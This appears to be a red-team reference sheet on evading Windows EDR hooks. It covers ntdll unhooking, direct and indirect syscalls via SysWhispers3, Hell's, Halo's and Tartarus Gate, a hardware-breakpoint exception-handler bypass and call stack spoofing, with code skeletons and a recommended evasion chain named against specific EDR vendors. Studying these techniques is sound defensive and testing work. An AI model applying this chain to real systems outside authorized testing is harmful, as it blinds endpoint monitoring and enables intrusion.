# Unhook / Direct / Indirect Syscall Technique List

> Authorized red team engagements / adversarial exercises / own-product testing only; use against unauthorized targets is prohibited.

This document summarizes the currently mainstream "bypass user-mode hooks" techniques, from the classic unhook to the newest hardware breakpoint Blindside.
All techniques map to MITRE ATT&CK T1562.001 / T1027 / T1055 for easy report output.

## 1. Peruns Fart / Fresh Ntdll from disk

### Principle

EDR hooks all live in **the ntdll.dll in the current process's memory**. The on-disk `C:\Windows\System32\ntdll.dll` is clean.
So simply remapping the on-disk ntdll into the current process and overwriting the in-memory `.text` section erases the hooks.

```text
current process ntdll.dll (RWX)
  ┌─────────────────────────┐
  │ .text (contains EDR hook jmp) │ ◄── overwrite with clean on-disk .text
  └─────────────────────────┘
        ▲
        │ NtMapViewOfSection(disk_ntdll)
        │
  disk C:\Windows\System32\ntdll.dll  ← clean
```

### Implementation points

```c
// Steps:
// 1. CreateFileW("\\Device\\HarddiskVolumeX\\Windows\\System32\\ntdll.dll")  // use a native path to bypass monitoring
// 2. NtCreateSection (SEC_IMAGE)
// 3. NtMapViewOfSection to a new address
// 4. Locate the .text section at the new address
// 5. NtProtectVirtualMemory to make the current ntdll .text RW
// 6. memcpy overwrite
// 7. NtProtectVirtualMemory to restore RX
```

### Notes

- `NtProtectVirtualMemory` itself may be hooked → chained problem. Solution: first call `NtProtectVirtualMemory` with a **direct syscall**
- Modern EDR already monitors W operations on ntdll memory via `NtProtectVirtualMemory`; this needs to be combined with an ETW patch
- Peruns Fart leaves `KERNEL_MODULE_LOAD` and `PROTECTVM` events under ETW-TI — you MUST suppress ETW first

## 2. Direct Syscall

### Principle

Do not call ntdll's exported functions; write your own syscall stub:

```asm
NtAllocateVirtualMemory:
    mov r10, rcx
    mov eax, 0x18      ; SSN (value on Win11 24H2; differs per version)
    syscall
    ret
```

The `syscall` instruction jumps straight from user mode into the kernel SSDT, skipping any user-mode hook.

### SysWhispers3 usage

```powershell
git clone https://github.com/klezVirus/SysWhispers3
cd SysWhispers3
python3 syswhispers.py --preset all --action edit -o syscalls
```

Output:

```text
syscalls.h    - function declarations
syscalls.c    - C glue code
syscalls.asm  - MASM assembly stubs
syscallsstubs.std.x64.asm  - standard direct syscall
```

In Visual Studio:

```text
1. Add the .asm to the project and enable MASM (Custom Build Tool)
2. include syscalls.h
3. Call Sw3NtAllocateVirtualMemory(...) in place of the original NtAllocateVirtualMemory
```

### Minimal direct syscall to NtCreateFile (C code skeleton)

```c
// syscalls.asm (excerpt)
// Sw3NtCreateFile PROC
//     mov [rsp +8], rcx
//     mov [rsp+16], rdx
//     mov [rsp+24], r8
//     mov [rsp+32], r9
//     sub rsp, 28h
//     mov ecx, 0x55           ; function hash (dynamic SSN resolution)
//     call Sw3GetSyscallNumber
//     add rsp, 28h
//     mov rcx, [rsp+8]
//     mov rdx, [rsp+16]
//     mov r8,  [rsp+24]
//     mov r9,  [rsp+32]
//     mov r10, rcx
//     syscall
//     ret
// Sw3NtCreateFile ENDP

#include <windows.h>
#include "syscalls.h"

int main(void) {
    HANDLE hFile = NULL;
    OBJECT_ATTRIBUTES oa;
    UNICODE_STRING uName;
    IO_STATUS_BLOCK iosb;
    WCHAR path[] = L"\\??\\C:\\Windows\\Temp\\edr_test.bin";

    uName.Buffer = path;
    uName.Length = (USHORT)(wcslen(path) * sizeof(WCHAR));
    uName.MaximumLength = uName.Length + sizeof(WCHAR);

    InitializeObjectAttributes(&oa, &uName, OBJ_CASE_INSENSITIVE, NULL, NULL);

    NTSTATUS st = Sw3NtCreateFile(
        &hFile,
        FILE_GENERIC_WRITE,
        &oa,
        &iosb,
        NULL,
        FILE_ATTRIBUTE_NORMAL,
        0,
        FILE_OVERWRITE_IF,
        FILE_SYNCHRONOUS_IO_NONALERT,
        NULL,
        0
    );

    if (st >= 0) {
        // writing some bytes omitted
        Sw3NtClose(hFile);
        return 0;
    }
    return (int)st;
}
```

### Drawbacks

- The syscall instruction resides in the implant's own `.text` section (not inside ntdll) → kernel-mode telemetry can easily spot a "syscall from non-ntdll address"
- That is why indirect syscall was invented

## 3. Indirect Syscall

### Principle

The syscall instruction still comes from ntdll.dll (a legitimate address); only the SSN and return address are under our own control:

```text
implant code:
    mov r10, rcx
    mov eax, <SSN>
    jmp [<address of some syscall;ret gadget in ntdll>]   ; the syscall is not in the implant
```

The gadget jumped to is usually the two-byte `syscall; ret` sequence at the end of an `Nt*` function.
The RIP seen by the kernel-mode ETW provider is an ntdll address, matching legitimate behavior patterns.

### SysWhispers3 indirect mode

```powershell
python3 syswhispers.py --preset all --action edit --mode jumper -o syscalls
# --mode jumper            => indirect syscall
# --mode jumper_randomized => randomize the jmp target to reduce signature
```

Generated stub:

```asm
Sw3NtAllocateVirtualMemory PROC
    mov [rsp+8], rcx
    ...
    mov ecx, 0x18                  ; function hash
    call Sw3GetSyscallNumber       ; returns SSN -> eax
    call Sw3GetSyscallAddress      ; returns the syscall;ret address in ntdll -> rbx
    ...
    mov r10, rcx
    jmp rbx                        ; jump to a legitimate syscall instruction inside ntdll
Sw3NtAllocateVirtualMemory ENDP
```

## 4. Hell's Gate / Halo's Gate / Tartarus Gate

All three are a progression in solving "dynamic SSN resolution".

### Hell's Gate

- Assumes ntdll is not hooked
- At implant startup, walks ntdll's `Nt*` exports and extracts the SSN from the first 4 bytes `mov eax, <SSN>`
- Advantage: SSNs are not hardcoded, so it works across Windows versions
- Drawback: if ntdll is already hooked (the first byte became jmp), extraction fails

### Halo's Gate

- Fixes the hook problem of Hell's Gate
- If a function is found to be hooked (not a standard prologue), **scan ±N functions up / down**
- Exploits the fact that `Nt*` function SSNs in ntdll increase consecutively; infer the hooked function's SSN from its neighbors

```text
Normal case:
  NtAllocateVirtualMemory  SSN = 0x18
  NtQueryInformationProcess SSN = 0x19
  NtProtectVirtualMemory    SSN = 0x50

If NtAllocateVirtualMemory is hooked and its SSN is invisible, look at the neighbors:
  previous unhooked export SSN = 0x17
  next unhooked export SSN = 0x19
  → NtAllocateVirtualMemory SSN = 0x18
```

### Tartarus Gate

- Handles advanced hooks that **changed the SSN but kept the syscall instruction**
- Also validates the SSN against the syscall;ret gadget address
- Combining the three provides the most stable indirect syscall foundation

### Reference implementation locations (after the bootstrap git clone)

```text
Hell's Gate:    am0nsec/HellsGate
Halo's Gate:    am0nsec/HellsGate (with fallback logic) / SafeBreach-Labs/HalosGate-PoC
Tartarus Gate:  trickster0/TartarusGate
SysWhispers3:   integrates all three
```

## 5. Hardware Breakpoint Blindside

### Principle

Use the debug registers `DR0-DR3` to set a hardware breakpoint at the entry of the EDR hook trampoline;
the VEH (Vectored Exception Handler) is then triggered on the breakpoint and changes RIP **directly past the hook trampoline**,
skipping the EDR's detection code and landing in ntdll's real syscall section.

### Advantages

- Does not write to ntdll memory (no `NtProtectVirtualMemory` alert)
- Does not require unhooking (the hook is still there, just bypassed)
- ETW-TI sees no memory modification

### Implementation skeleton

```c
// 1. AddVectoredExceptionHandler
// 2. Set DR0..DR3 at the entry of each hooked function (at most 4, with single-step rotation)
// 3. SetThreadContext(thread, &ctx) writes DRx
// 4. When the EDR hook trampoline triggers the hardware breakpoint -> VEH takes over
// 5. The VEH changes EXCEPTION_POINTERS->ContextRecord->Rip to a legitimate syscall;ret in ntdll
// 6. ContinueExecution

LONG CALLBACK Blindside(EXCEPTION_POINTERS* ep) {
    if (ep->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        DWORD64 rip = ep->ContextRecord->Rip;
        if (rip == g_hookedNtAllocVM) {
            // SSN is already in eax; R10 = RCX; jump to ntdll's syscall;ret
            ep->ContextRecord->Rip = (DWORD64)g_syscallGadget;
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
```

### Limitations

- DRx is per-thread → multithreaded targets must be set individually
- Some EDRs already hook `NtSetContextThread` / `NtGetContextThread`; use the earlier techniques to bypass them first
- Win11 22H2+ introduces HVCI / some anti-debug mitigations that may interfere

## 6. Call Stack Spoofing

### Problem

Modern EDR calls `RtlCaptureStackBackTrace` at the kernel entry of syscalls such as `NtAllocateVirtualMemory` / `NtCreateThreadEx`,
capturing the full call stack and reporting it. The implant's stack shows **non-image-backed memory** frames → high-confidence alert.

### Option A: CallStackSpoofer (William Burgess)

Implementation idea:

1. Before the syscall, swap the current thread stack → a forged legitimate stack
2. Fill the forged frames with fully legitimate return chains such as `kernel32!BaseThreadInitThunk → ntdll!RtlUserThreadStart`
3. After the syscall returns, swap back to the real stack

### Option B: SilentMoonwalk

More aggressive, using a desynchronized stack:

```text
Execution flow:
  implant code  →  custom trampoline (modifies RSP / RBP / stack contents)
                ↓
                syscall (RtlCaptureStackBackTrace sees the forged stack)
                ↓
                trampoline restores → continue implant code
```

The key is unwinding: make `RtlVirtualUnwind` walk into the forged `RUNTIME_FUNCTION` / `UNWIND_INFO` chain.

### Practical OPSEC advice

- call stack spoof + indirect syscall + ETW patch is currently a fairly reliable combination for getting past CrowdStrike / SentinelOne
- spoof during sleep too; spoofing only at execution time is not enough (EDR samples periodically)

## 7. Technique selection comparison table

| Technique | Countered by | Complexity | Current effectiveness | ATT&CK |
|------|------|--------|------------|--------|
| Peruns Fart | user-mode hooks | low | medium (easily caught by ETW) | T1562.001 |
| Direct syscall (SysWhispers) | user-mode hooks | low | low-medium (kernel sees RIP inside the implant) | T1106 / T1562.001 |
| Indirect syscall (jumper) | user-mode hooks + kernel RIP detection | medium | medium-high | T1106 |
| Hell's / Halo's / Tartarus | SSN resolution | medium | high (infrastructure) | T1027 |
| HWBP Blindside | hooks + no memory writes | high | high | T1562.001 |
| CallStackSpoofer / SilentMoonwalk | call stack telemetry | high | high | T1564 |

Recommended practical chain: **Halo's Gate + indirect syscall + CallStackSpoofer + ETW patch**.

## References

- SysWhispers3: <https://github.com/klezVirus/SysWhispers3>
- Hell's Gate / Halo's Gate POC: <https://github.com/am0nsec/HellsGate>, <https://github.com/SafeBreach-Labs/HalosGate-PoC>
- Tartarus Gate: <https://github.com/trickster0/TartarusGate>
- CallStackSpoofer: <https://github.com/WithSecureLabs/CallStackSpoofer>
- SilentMoonwalk: <https://github.com/klezVirus/SilentMoonwalk>
- Blindside (hardware breakpoint): <https://www.cyberark.com/resources/threat-research-blog/blindside-a-new-technique-for-edr-evasion-with-hardware-breakpoints>
- MITRE T1562.001: <https://attack.mitre.org/techniques/T1562/001/>

## Routing callback

Unhooking is only half of the bypass; the other half is telemetry blinding: proceed to `references/telemetry-blinding.md`.
